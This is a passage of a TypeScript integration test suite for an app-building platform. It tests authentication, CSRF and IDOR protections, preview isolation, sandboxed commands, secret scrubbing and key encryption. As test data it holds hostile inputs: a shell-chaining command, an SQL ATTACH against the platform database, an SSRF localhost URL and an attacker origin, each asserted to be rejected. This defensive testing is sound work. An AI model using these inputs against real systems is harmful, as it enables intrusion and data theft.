import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import JSZip from 'jszip';

import { setupPostgresTestEnv } from './testing/postgresTestEnv';

const tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-api-test-'));
const pgEnv = await setupPostgresTestEnv('api_int');
process.env.CARMEN_DATA_DIR = tempDir;
process.env.CARMEN_DISABLE_AUTO_START = '1';
process.env.CARMEN_MASTER_KEY = 'integration-test-master-key-secret-value-1234';
delete process.env.SMTP_HOST;

const { app, resetRateLimitsForTest } = await import('../server');
const { asyncDb, closeDatabaseAsync, initDatabaseAsync } = await import('./db');
const { projectRuntime } = await import('./runtime/sandbox');
const { hashSessionToken } = await import('./security');
const { hydrateVersionSnapshotAsync } = await import('./agent/orchestrator');

let server: http.Server;
let baseUrl = '';

test.before(async () => {
  await initDatabaseAsync();
  await new Promise<void>((resolve) => {
    server = app.listen(0, '127.0.0.1', () => {
      const addr = server.address();
      if (addr && typeof addr === 'object') {
        baseUrl = `http://127.0.0.1:${addr.port}`;
      }
      resolve();
    });
  });
});

test.after(async () => {
  projectRuntime.stopAllProcesses();
  await new Promise<void>((resolve) => server.close(() => resolve()));
  await closeDatabaseAsync().catch(() => {});
  await pgEnv.drop().catch(() => {});
  try {
    fs.rmSync(tempDir, { recursive: true, force: true });
  } catch {
    // ignore
  }
});

function extractSessionCookieToken(headers: Headers): string {
  const raw = headers.get('set-cookie') || '';
  const m = raw.match(/(?:^|,\s*)carmen_session=([^;,\s]+)/);
  return m ? decodeURIComponent(m[1]) : '';
}

async function apiJson(
  urlPath: string,
  options: {
    method?: string;
    token?: string;
    previewToken?: string;
    cookie?: string;
    origin?: string;
    body?: unknown;
  } = {}
) {
  const headers: Record<string, string> = {};
  if (options.body !== undefined) headers['Content-Type'] = 'application/json';
  if (options.token) headers['Authorization'] = `Bearer ${options.token}`;
  if (options.previewToken) headers['X-Carmen-Preview-Token'] = options.previewToken;
  if (options.cookie) headers['Cookie'] = options.cookie;
  if (options.origin) headers['Origin'] = options.origin;

  const res = await fetch(`${baseUrl}${urlPath}`, {
    method: options.method || 'GET',
    headers,
    body: options.body !== undefined ? JSON.stringify(options.body) : undefined,
    redirect: 'manual',
  });
  const text = await res.text();
  let json: Record<string, unknown> = {};
  try {
    json = text ? (JSON.parse(text) as Record<string, unknown>) : {};
  } catch {
    // raw text
  }
  return { status: res.status, headers: res.headers, text, json, cookieToken: extractSessionCookieToken(res.headers) };
}

test('Auth security: register, login, logout invalidation, magic-link no-takeover, and CSRF origin check', async () => {
  resetRateLimitsForTest();

  const regA = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'password123', name: 'Alice' },
  });
  assert.equal(regA.status, 201);
  assert.equal(regA.json.sessionToken, undefined, 'S4: sessionToken must not be returned in JSON by default');
  const tokenA = regA.cookieToken;
  assert.ok(tokenA.length > 20);
  const setCookie = regA.headers.get('set-cookie') || '';
  assert.match(setCookie, /carmen_session=/);
  assert.match(setCookie, /HttpOnly/i);
  assert.match(setCookie, /SameSite=Lax/i);

  // Wrong password rejected
  const badLogin = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'wrong-password' },
  });
  assert.equal(badLogin.status, 401);

  // Magic link must NOT immediately log in an existing account when SMTP is unconfigured
  const magic = await apiJson('/api/auth/magic-link', {
    method: 'POST',
    body: { email: 'alice@example.com' },
  });
  assert.equal(magic.status, 501);
  assert.equal(magic.json.sessionToken, undefined);

  // CSRF check: cookie-only POST with cross-origin Origin header must be rejected with 403
  const cookieHeader = setCookie.split(';')[0];
  const csrfBlocked = await apiJson('/api/projects', {
    method: 'POST',
    cookie: cookieHeader,
    origin: 'https://evil-attacker.example',
    body: { name: 'CSRF Attack Project' },
  });
  assert.equal(csrfBlocked.status, 403);

  // Same cookie-only POST with matching Origin succeeds
  const csrfAllowed = await apiJson('/api/projects', {
    method: 'POST',
    cookie: cookieHeader,
    origin: baseUrl,
    body: { name: 'Legit Cookie Project' },
  });
  assert.equal(csrfAllowed.status, 201);

  // Session token is stored as SHA-256 hash (never plaintext) and legacy plaintext rows are rejected
  const rawCount = await asyncDb.get<{ c: number | string }>('SELECT COUNT(*) AS c FROM sessions WHERE token = ?', tokenA);
  assert.equal(Number(rawCount?.c ?? 0), 0, 'sessions table must never store plaintext token');
  const expectedDigest = hashSessionToken(tokenA);
  assert.equal(expectedDigest.length, 64, 'session token digest must be full 256-bit (64 hex chars)');
  const hashedCount = await asyncDb.get<{ c: number | string }>('SELECT COUNT(*) AS c FROM sessions WHERE token = ?', expectedDigest);
  assert.equal(Number(hashedCount?.c ?? 0), 1, 'sessions table must store full 256-bit SHA-256 digest of session token');

  const userIdA = String((regA.json.user as { id: string }).id);
  const legacyPlaintextToken = 'legacy_plaintext_session_token_999';
  await asyncDb.run(
    `INSERT INTO sessions (token, user_id, expires_at) VALUES (?, ?, datetime('now', '+1 day'))`,
    legacyPlaintextToken,
    userIdA
  );
  const legacyAttempt = await apiJson('/api/auth/me', { token: legacyPlaintextToken });
  assert.equal(legacyAttempt.status, 401, 'Legacy unhashed session row must be rejected');

  // Logout invalidates the session token
  const logoutRes = await apiJson('/api/auth/logout', { method: 'POST', token: tokenA });
  assert.equal(logoutRes.status, 200);
  const afterLogout = await apiJson('/api/auth/me', { token: tokenA });
  assert.equal(afterLogout.status, 401);
});

test('Authorization & IDOR protection: User B is blocked from User A projects, keys, and previews', async () => {
  resetRateLimitsForTest();

  const loginA = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'password123' },
  });
  const tokenA = loginA.cookieToken;

  const regB = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'bob@example.com', password: 'password123', name: 'Bob' },
  });
  const tokenB = regB.cookieToken;

  // User A creates a project and a provider key
  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Alice Private Todo', templateId: 'web-todo-sqlite' },
  });
  assert.equal(projRes.status, 201);
  const projectAId = String((projRes.json.project as { id: string }).id);

  const keyRes = await apiJson('/api/providers/keys', {
    method: 'POST',
    token: tokenA,
    body: { provider: 'openai', label: 'Alice Key', apiKey: 'sk-alice-secret-key-999999', tierDeclared: 'paid' },
  });
  assert.equal(keyRes.status, 201);
  const keyAId = String((keyRes.json.key as { id: string }).id);

  // User B tries to access User A's project workspace, files, DB, terminal, preview-token, and export
  assert.equal((await apiJson(`/api/projects/${projectAId}/workspace`, { token: tokenB })).status, 404);
  assert.equal(
    (
      await apiJson(`/api/projects/${projectAId}/files`, {
        method: 'PUT',
        token: tokenB,
        body: { path: 'index.html', content: 'hacked' },
      })
    ).status,
    404
  );
  assert.equal((await apiJson(`/api/projects/${projectAId}/database`, { token: tokenB })).status, 404);
  assert.equal(
    (
      await apiJson(`/api/projects/${projectAId}/terminal/run`, {
        method: 'POST',
        token: tokenB,
        body: { cmd: 'ls' },
      })
    ).status,
    404
  );
  assert.equal((await apiJson(`/api/projects/${projectAId}/preview-token`, { token: tokenB })).status, 404);
  assert.equal((await apiJson(`/api/projects/${projectAId}/export.zip`, { token: tokenB })).status, 404);

  // User B tries to bind User A's provider key to User B's profile
  const hijackKey = await apiJson('/api/auth/profile', {
    method: 'PATCH',
    token: tokenB,
    body: { defaultProviderKeyId: keyAId },
  });
  assert.equal(hijackKey.status, 403);

  // Preview isolation: unauthenticated and User B cannot access User A's preview or preview SQLite API
  assert.equal((await apiJson(`/preview/${projectAId}/`)).status, 401);
  assert.equal((await apiJson(`/preview/${projectAId}/api/todos`)).status, 401);
  assert.equal((await apiJson(`/preview/${projectAId}/`, { token: tokenB })).status, 403);
  assert.equal((await apiJson(`/preview/${projectAId}/api/todos`, { token: tokenB })).status, 403);

  // User A obtains a scoped preview token and accesses isolated preview + SQLite CRUD
  const ptRes = await apiJson(`/api/projects/${projectAId}/preview-token`, { token: tokenA });
  assert.equal(ptRes.status, 200);
  const previewToken = String(ptRes.json.token);

  const previewHtml = await apiJson(`/preview/${projectAId}/`, { previewToken });
  assert.equal(previewHtml.status, 200);
  const cspHeader = previewHtml.headers.get('content-security-policy') || '';
  assert.match(cspHeader, new RegExp(`connect-src [^;]*?/preview/${projectAId}/(?:;|$)`));
  assert.equal(/connect-src[^;]*\bhttps:(?:\s|;|$)/.test(cspHeader), false, 'Preview CSP connect-src must block arbitrary https: outbound exfiltration');
  assert.equal(previewHtml.headers.get('access-control-allow-credentials'), null);
  assert.equal(previewHtml.text.includes(previewToken), false, 'Preview HTML must NEVER contain previewToken');

  // CRUD through header-scoped preview token works cleanly
  const insertTodo = await apiJson(`/preview/${projectAId}/api/todos`, {
    method: 'POST',
    previewToken,
    body: { title: 'Verify isolated preview CRUD', priority: 'high' },
  });
  assert.equal(insertTodo.status, 201);
  const listTodos = await apiJson(`/preview/${projectAId}/api/todos`, { previewToken });
  assert.equal(listTodos.status, 200);
  assert.ok(Array.isArray(listTodos.json.rows) && listTodos.json.rows.length > 0);

  // Reject preview tokens placed in URL path (/t/:token/) or query string (?pt=)
  const urlPathTokenRes = await apiJson(`/preview/${projectAId}/t/${previewToken}/`);
  assert.equal(urlPathTokenRes.status, 403);
  assert.equal(urlPathTokenRes.json.code, 'URL_TOKEN_FORBIDDEN');
  assert.equal(urlPathTokenRes.text.includes(previewToken), false);

  const queryTokenRes = await apiJson(`/preview/${projectAId}/?pt=${encodeURIComponent(previewToken)}`);
  assert.equal(queryTokenRes.status, 403);
  assert.equal(queryTokenRes.text.includes(previewToken), false);

  // HttpOnly path-scoped session cookie flow works without token in URL
  const previewSess = await apiJson(`/preview/${projectAId}/session`, {
    method: 'POST',
    previewToken,
    origin: baseUrl,
  });
  assert.equal(previewSess.status, 200);
  const previewSetCookie = previewSess.headers.get('set-cookie') || '';
  assert.match(previewSetCookie, /HttpOnly/i);
  assert.match(previewSetCookie, new RegExp(`Path=/preview/${projectAId}/`, 'i'));
  const previewCookiePair = previewSetCookie.split(';')[0];
  const cookiePreviewHtml = await apiJson(`/preview/${projectAId}/`, { cookie: previewCookiePair });
  assert.equal(cookiePreviewHtml.status, 200);
  assert.equal(cookiePreviewHtml.text.includes(previewToken), false);

  // Untrusted CORS origin is NOT granted Access-Control-Allow-Origin
  const evilCorsRes = await apiJson(`/preview/${projectAId}/api/todos`, {
    previewToken,
    origin: 'https://evil-attacker.example',
  });
  assert.equal(evilCorsRes.headers.get('access-control-allow-origin'), null);

  // Expired preview token is rejected with 403 INVALID_TOKEN
  const { createPreviewToken } = await import('./security');
  const expiredToken = createPreviewToken(projectAId, String((await apiJson('/api/auth/me', { token: tokenA })).json.user && ((await apiJson('/api/auth/me', { token: tokenA })).json.user as { id: string }).id), -30);
  const expiredRes = await apiJson(`/preview/${projectAId}/`, { previewToken: expiredToken });
  assert.equal(expiredRes.status, 403);

  // User B's project rejects User A's preview token (strict project scope)
  const projBRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenB,
    body: { name: 'Bob Project' },
  });
  const projectBId = String((projBRes.json.project as { id: string }).id);
  const crossProjectPreview = await apiJson(`/preview/${projectBId}/`, { previewToken });
  assert.equal(crossProjectPreview.status, 403);
});

test('Real sandbox execution runs real node commands and strips host secrets from child env', async () => {
  resetRateLimitsForTest();

  const loginA = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'password123' },
  });
  const tokenA = loginA.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Sandbox Exec Test' },
  });
  const projectId = String((projRes.json.project as { id: string }).id);

  // Real Node execution returns actual version & exitCode 0
  const nodeVer = await apiJson(`/api/projects/${projectId}/terminal/run`, {
    method: 'POST',
    token: tokenA,
    body: { cmd: 'node -v' },
  });
  assert.equal(nodeVer.status, 200);
  assert.equal(nodeVer.json.ok, true);
  assert.equal(nodeVer.json.exitCode, 0);
  assert.match(String(nodeVer.json.stdout || nodeVer.json.output), /^v\d+\.\d+/);

  // Save a real script to workspace and verify host secrets (CARMEN_MASTER_KEY) are stripped from child env
  const saveScript = await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'check_env.mjs',
      content: 'console.log(process.env.CARMEN_MASTER_KEY ? "LEAKED" : "CLEAN_ENV");\n',
    },
  });
  assert.equal(saveScript.status, 200);

  const envCheck = await apiJson(`/api/projects/${projectId}/terminal/run`, {
    method: 'POST',
    token: tokenA,
    body: { cmd: 'node check_env.mjs' },
  });
  assert.equal(envCheck.status, 200);
  assert.equal(envCheck.json.ok, true);
  assert.equal(String(envCheck.json.stdout).trim(), 'CLEAN_ENV');

  // Dangerous shell chaining is rejected
  const blocked = await apiJson(`/api/projects/${projectId}/terminal/run`, {
    method: 'POST',
    token: tokenA,
    body: { cmd: 'node -v && whoami' },
  });
  assert.equal(blocked.json.ok, false);

  // SQLite ATTACH DATABASE in schema.sql is blocked
  const attachSave = await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'schema.sql', content: "ATTACH DATABASE '/app/applet/data/carmen.db' AS stolen;" },
  });
  assert.equal(attachSave.status, 200);
  assert.equal(attachSave.json.runtimeStatus, 'error');
  assert.match(String(attachSave.json.runtimeError), /ATTACH/i);
});

test('ZIP export excludes secrets/env and scrubs embedded API keys', async () => {
  resetRateLimitsForTest();

  const loginA = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'password123' },
  });
  const tokenA = loginA.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Clean Export Project' },
  });
  const projectId = String((projRes.json.project as { id: string }).id);

  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'app.js', content: 'const token = "sk-ant-secret-must-be-scrubbed-123456";' },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: '.env', content: 'SECRET_TOKEN=topsecret' },
  });

  const zipRes = await fetch(`${baseUrl}/api/projects/${projectId}/export.zip`, {
    headers: { Authorization: `Bearer ${tokenA}` },
  });
  assert.equal(zipRes.status, 200);
  const zipBuf = Buffer.from(await zipRes.arrayBuffer());
  const zip = await JSZip.loadAsync(zipBuf);
  assert.equal(zip.file('.env'), null, '.env must be excluded from ZIP export');
  const appJs = await zip.file('app.js')?.async('string');
  assert.ok(appJs);
  assert.equal(appJs.includes('sk-ant-secret'), false, 'Embedded API keys must be scrubbed');
});

test('Dedicated Coarena AI provider CRUD, sandbox-status, and preview-error reporting', async () => {
  resetRateLimitsForTest();

  const loginA = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'password123' },
  });
  const tokenA = loginA.cookieToken;

  // 1) Sandbox status endpoint reports honest OS isolation status
  const sbRes = await apiJson('/api/system/sandbox-status', { token: tokenA });
  assert.equal(sbRes.status, 200);
  const sandbox = sbRes.json.sandbox as { driver: string; osLevelIsolation: boolean };
  assert.ok(['docker', 'podman', 'linux-namespace', 'restricted-host'].includes(sandbox.driver));
  assert.equal(typeof sandbox.osLevelIsolation, 'boolean');

  // 2) Dedicated Coarena AI key save, encryption, masking, SSRF validation, and deletion
  const ssrfCoarena = await apiJson('/api/providers/keys', {
    method: 'POST',
    token: tokenA,
    body: {
      provider: 'coarena',
      label: 'Bad SSRF Coarena',
      apiKey: 'coa_secret_key_1234567890abcdef',
      baseUrl: 'https://127.0.0.1/api/v1',
      tierDeclared: 'free',
    },
  });
  assert.equal(ssrfCoarena.status, 400);

  const coaKeyRes = await apiJson('/api/providers/keys', {
    method: 'POST',
    token: tokenA,
    body: {
      provider: 'coarena',
      label: 'Coarena AI Main',
      apiKey: 'coa_secret_key_1234567890abcdef',
      tierDeclared: 'free',
    },
  });
  assert.equal(coaKeyRes.status, 201);
  const coaKey = coaKeyRes.json.key as { id: string; provider: string; keyLast4: string; label: string };
  assert.equal(coaKey.provider, 'coarena');
  assert.equal(coaKey.keyLast4, 'cdef');
  assert.equal(coaKey.label, 'Coarena AI Main');

  // Verify stored encrypted in PostgreSQL (never plaintext!)
  const dbRow = await asyncDb.get<{ encrypted_key: string }>(
    'SELECT encrypted_key FROM provider_keys WHERE id = ?',
    coaKey.id
  );
  assert.ok(dbRow);
  assert.equal(dbRow.encrypted_key.includes('coa_secret_key'), false);

  // Clean up test Coarena key
  assert.equal((await apiJson(`/api/providers/keys/${coaKey.id}`, { method: 'DELETE', token: tokenA })).status, 200);

  // 3) Preview runtime error reporting appends to project logs
  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Preview Error Test' },
  });
  const projectId = String((projRes.json.project as { id: string }).id);
  const errReport = await apiJson(`/api/projects/${projectId}/preview-error`, {
    method: 'POST',
    token: tokenA,
    body: { message: 'ReferenceError: foo is not defined' },
  });
  assert.equal(errReport.status, 200);
  assert.match(projectRuntime.getLastError(projectId) || '', /ReferenceError: foo is not defined/);
});

test('Auth rate limiter enforces 429 on excessive brute-force attempts', async () => {
  resetRateLimitsForTest();
  let lastStatus = 200;
  for (let i = 0; i < 27; i += 1) {
    const res = await apiJson('/api/auth/login', {
      method: 'POST',
      body: { email: 'alice@example.com', password: 'wrong' },
    });
    lastStatus = res.status;
    if (lastStatus === 429) break;
  }
  assert.equal(lastStatus, 429);
});

test('Demo login is disabled by default, opt-in via CARMEN_ENABLE_DEMO=1 with rate limit, and magic-link stays 501', async () => {
  resetRateLimitsForTest();
  delete process.env.CARMEN_ENABLE_DEMO;

  const sessOff = await apiJson('/api/auth/session');
  assert.equal(sessOff.status, 200);
  assert.equal(sessOff.json.demoEnabled, false);
  assert.equal(sessOff.json.emailEnabled, false);

  const demoBlocked = await apiJson('/api/auth/demo', { method: 'POST' });
  assert.equal(demoBlocked.status, 403);

  process.env.SMTP_HOST = 'smtp.example.com';
  const beforeTokenCount = Number((await asyncDb.get<{ cnt: number | string }>('SELECT COUNT(*) AS cnt FROM magic_link_tokens'))?.cnt ?? 0);
  const magicWithSmtp = await apiJson('/api/auth/magic-link', {
    method: 'POST',
    body: { email: 'alice@example.com' },
  });
  assert.equal(magicWithSmtp.status, 501);
  assert.equal(magicWithSmtp.json.code, 'EMAIL_TRANSPORT_UNAVAILABLE');
  const afterTokenCount = Number((await asyncDb.get<{ cnt: number | string }>('SELECT COUNT(*) AS cnt FROM magic_link_tokens'))?.cnt ?? 0);
  assert.equal(afterTokenCount, beforeTokenCount, '501 fail-closed must create zero magic_link_tokens rows');
  delete process.env.SMTP_HOST;

  process.env.CARMEN_ENABLE_DEMO = '1';
  const sessOn = await apiJson('/api/auth/session');
  assert.equal(sessOn.status, 200);
  assert.equal(sessOn.json.demoEnabled, true);

  const demoAllowed = await apiJson('/api/auth/demo', { method: 'POST' });
  assert.equal(demoAllowed.status, 200);
  assert.ok(demoAllowed.cookieToken.length > 20);

  delete process.env.CARMEN_ENABLE_DEMO;
});

test('Unrestricted platform .env fallback, BYOK priority, and in-place BYOK key rotation work cleanly', async () => {
  resetRateLimitsForTest();
  const prevGeminiKey = process.env.GEMINI_API_KEY;
  const prevOpenRouterKey = process.env.OPENROUTER_API_KEY;

  try {
    delete process.env.GEMINI_API_KEY;
    delete process.env.OPENROUTER_API_KEY;

    // 1) User without platform env or BYOK has 0 keys
    const regNoKey = await apiJson('/api/auth/register', {
      method: 'POST',
      body: { email: 'nokey-fallback@example.com', password: 'password123', name: 'No Key' },
    });
    assert.equal(regNoKey.status, 201);
    const token = regNoKey.cookieToken;
    const emptyKeys = await apiJson('/api/providers/keys', { token });
    assert.equal((emptyKeys.json.keys as unknown[]).length, 0);

    // 2) Setting platform .env fallback keys exposes them immediately without any daily quota gate
    process.env.GEMINI_API_KEY = 'AIzaTestPlatformFallback0000000001';
    process.env.OPENROUTER_API_KEY = 'sk-or-v1-platformfallback00000002';

    const platKeys = await apiJson('/api/providers/keys', { token });
    const keysList = platKeys.json.keys as Array<{ id: string; provider: string; isServerEnv: boolean; keyLast4: string }>;
    assert.equal(keysList.length, 2);
    assert.ok(keysList.some((k) => k.id === 'key_platform_gemini' && k.isServerEnv === true && k.keyLast4 === '0001'));
    assert.ok(keysList.some((k) => k.id === 'key_platform_openrouter' && k.isServerEnv === true && k.keyLast4 === '0002'));

    // 3) Adding a user BYOK key takes strict priority over platform .env fallback for the same provider
    const addByok = await apiJson('/api/providers/keys', {
      method: 'POST',
      token,
      body: {
        provider: 'gemini',
        label: 'My Gemini BYOK',
        apiKey: 'AIzaUserByokPriorityKey0000007777',
        tierDeclared: 'free',
      },
    });
    assert.equal(addByok.status, 201);
    const byokKey = addByok.json.key as { id: string; keyLast4: string; isServerEnv?: boolean };
    assert.equal(byokKey.keyLast4, '7777');

    const { resolveEffectiveProviderConfig } = await import('./providers');
    const resolved = resolveEffectiveProviderConfig({
      userByokConfigs: [
        {
          providerKeyId: byokKey.id,
          provider: 'gemini',
          label: 'My Gemini BYOK',
          apiKey: 'AIzaUserByokPriorityKey0000007777',
          tierDeclared: 'free',
        },
      ],
      requestedProviderKeyId: 'key_platform_gemini',
    });
    assert.ok(resolved);
    assert.equal(resolved.providerKeyId, byokKey.id, 'BYOK key must take priority over platform .env key');

    // 4) In-place BYOK key rotation updates encrypted secret & keyLast4 without leaking plaintext
    const rotateRes = await apiJson(`/api/providers/keys/${byokKey.id}`, {
      method: 'PATCH',
      token,
      body: {
        label: 'My Gemini BYOK Rotated',
        apiKey: 'AIzaUserRotatedKeyValue0000009999',
      },
    });
    assert.equal(rotateRes.status, 200);
    const rotatedKey = rotateRes.json.key as { id: string; label: string; keyLast4: string };
    assert.equal(rotatedKey.id, byokKey.id);
    assert.equal(rotatedKey.label, 'My Gemini BYOK Rotated');
    assert.equal(rotatedKey.keyLast4, '9999');
    assert.equal(rotateRes.text.includes('AIzaUserRotatedKeyValue'), false);
  } finally {
    if (prevGeminiKey === undefined) delete process.env.GEMINI_API_KEY;
    else process.env.GEMINI_API_KEY = prevGeminiKey;
    if (prevOpenRouterKey === undefined) delete process.env.OPENROUTER_API_KEY;
    else process.env.OPENROUTER_API_KEY = prevOpenRouterKey;
  }
});

test('Version restore creates an automatic pre-restore backup snapshot before overwriting files', async () => {
  resetRateLimitsForTest();

  const loginA = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'password123' },
  });
  const tokenA = loginA.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Restore Backup Test', templateId: 'web-todo-sqlite' },
  });
  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  // Read the initial snapshot created automatically on project creation
  const wsBefore = await apiJson(`/api/projects/${projectId}/workspace`, { token: tokenA });
  assert.equal(wsBefore.status, 200);
  const versions = wsBefore.json.versions as Array<{ id: string; label: string }>;
  assert.ok(versions.length >= 1);
  const v1Id = versions[0].id;
  const v1Label = versions[0].label;

  // Modify a file without creating a manual snapshot
  const putRes = await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'pre-restore-marker.txt', content: 'UNSAVED_WORK_KEEP_IN_BACKUP' },
  });
  assert.equal(putRes.status, 200);

  // Restore back to v1
  const restoreRes = await apiJson(`/api/projects/${projectId}/versions/${v1Id}/restore`, {
    method: 'POST',
    token: tokenA,
  });
  assert.equal(restoreRes.status, 200);
  const backupVersionId = String(restoreRes.json.backupVersionId);
  assert.ok(backupVersionId.length > 0);

  // Confirm marker file was removed from active workspace, while backup snapshot preserves it
  const wsAfter = await apiJson(`/api/projects/${projectId}/workspace`, { token: tokenA });
  const filesAfter = wsAfter.json.files as Array<{ path: string }>;
  assert.equal(filesAfter.some((f) => f.path === 'pre-restore-marker.txt'), false);

  const backupRow = await asyncDb.get<{ label: string; snapshot_json: string | Record<string, unknown> }>(
    'SELECT label, snapshot_json FROM project_versions WHERE id = ? AND project_id = ?',
    backupVersionId,
    projectId
  );
  assert.ok(backupRow);
  assert.ok(backupRow.label.includes(`Sebelum pulihkan: ${v1Label}`));
  const snapshotStr =
    typeof backupRow.snapshot_json === 'string'
      ? backupRow.snapshot_json
      : JSON.stringify(backupRow.snapshot_json);
  const backupFiles = await hydrateVersionSnapshotAsync(projectId, snapshotStr);
  assert.ok(backupFiles, 'Backup snapshot must hydrate cleanly');
  assert.equal(backupFiles['pre-restore-marker.txt'], 'UNSAVED_WORK_KEEP_IN_BACKUP');
});

test('Custom-PK queryTable, Sec-Fetch-Site CSRF, and JSON /api/* 404', async () => {
  resetRateLimitsForTest();

  const loginA = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'password123' },
  });
  const tokenA = loginA.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Custom PK and Table Test', type: 'web' },
  });
  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  // 1. Unknown /api/* route must return JSON 404
  const notFoundRes = await apiJson('/api/this-route-does-not-exist', { token: tokenA });
  assert.equal(notFoundRes.status, 404);
  assert.ok(notFoundRes.json.error);

  // 2. Cookie request without Origin/Referer but with Sec-Fetch-Site: cross-site must be rejected (403)
  const crossSiteRes = await fetch(`${baseUrl}/api/projects/${projectId}/files`, {
    method: 'PUT',
    headers: {
      'Content-Type': 'application/json',
      Cookie: `carmen_session=${tokenA}`,
      'Sec-Fetch-Site': 'cross-site',
    },
    body: JSON.stringify({ path: 'blocked.txt', content: 'x' }),
  });
  assert.equal(crossSiteRes.status, 403);

  // 3. Table without `id` column works via preview GET /api/:table (no `no such column: id` error)
  const putSchema = await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'schema.sql',
      content: `CREATE TABLE IF NOT EXISTS custom_pk_items (sku TEXT PRIMARY KEY, qty INTEGER NOT NULL);
INSERT OR IGNORE INTO custom_pk_items (sku, qty) VALUES ('SKU-001', 5);`,
    },
  });
  assert.equal(putSchema.status, 200);

  const previewTokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token: tokenA });
  const pToken = String(previewTokRes.json.token);
  const rowsRes = await fetch(`${baseUrl}/preview/${projectId}/api/custom_pk_items`, {
    headers: { 'X-Carmen-Preview-Token': pToken },
  });
  assert.equal(rowsRes.status, 200);
  const rowsJson = (await rowsRes.json()) as { rows: Array<{ sku: string; qty: number }> };
  assert.equal(rowsJson.rows.length, 1);
  assert.equal(rowsJson.rows[0].sku, 'SKU-001');
});

test('Preview pipeline handles HTML, React/Vite+Tailwind, assets/fonts, CSP, error statuses (401/403/404/500), and refresh after edits', async () => {
  resetRateLimitsForTest();

  const loginA = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'password123' },
  });
  const tokenA = loginA.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Preview Full Verification' },
  });
  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token: tokenA });
  const pToken = String(tokRes.json.token);

  // 1) Simple HTML + external HTTPS stylesheet/script + local CSS/JS
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'styles.css', content: 'body { background: #111; color: #eee; }' },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'app.js', content: 'window.__LOADED_APP__ = true;' },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'index.html',
      content: `<!doctype html>
<html>
<head>
  <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter:wght@400;600&display=swap" />
  <link rel="stylesheet" href="/styles.css" />
</head>
<body>
  <div id="greeting">Halo CARMEN</div>
  <img src="/logo.svg" alt="logo" />
  <script src="https://cdn.jsdelivr.net/npm/dayjs@1/dayjs.min.js"></script>
  <script src="/app.js"></script>
</body>
</html>`,
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'public/logo.svg', content: '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><circle cx="5" cy="5" r="4"/></svg>' },
  });

  const htmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: {
      'X-Forwarded-Proto': 'http',
      'X-Carmen-Preview-Token': pToken,
    },
  });
  assert.equal(htmlRes.status, 200);
  assert.equal(htmlRes.headers.get('cache-control'), 'no-store');
  const htmlText = await htmlRes.text();
  assert.match(htmlText, new RegExp(`<base href="[^"]*/preview/${projectId}/"`));
  assert.match(htmlText, new RegExp(`data-carmen-asset="/preview/${projectId}/styles\\.css"`));
  assert.match(htmlText, new RegExp(`data-carmen-asset="/preview/${projectId}/app\\.js"`));
  assert.equal(htmlText.includes(pToken), false, 'Preview HTML must never leak token');
  assert.match(htmlText, /window\.__LOADED_APP__ = true/);
  assert.match(htmlText, /data:image\/svg\+xml;base64,/);
  assert.match(htmlText, /https:\/\/fonts\.googleapis\.com/);
  assert.match(htmlText, /carmen-preview-ready/);
  assert.match(htmlText, /carmen-preview-fetch/);
  assert.match(htmlText, /securitypolicyviolation/);

  const csp = htmlRes.headers.get('content-security-policy') || '';
  assert.match(csp, new RegExp(`script-src http://[^;]+/preview/${projectId}/[^;]*https:`));
  assert.match(csp, new RegExp(`style-src http://[^;]+/preview/${projectId}/[^;]*https:`));
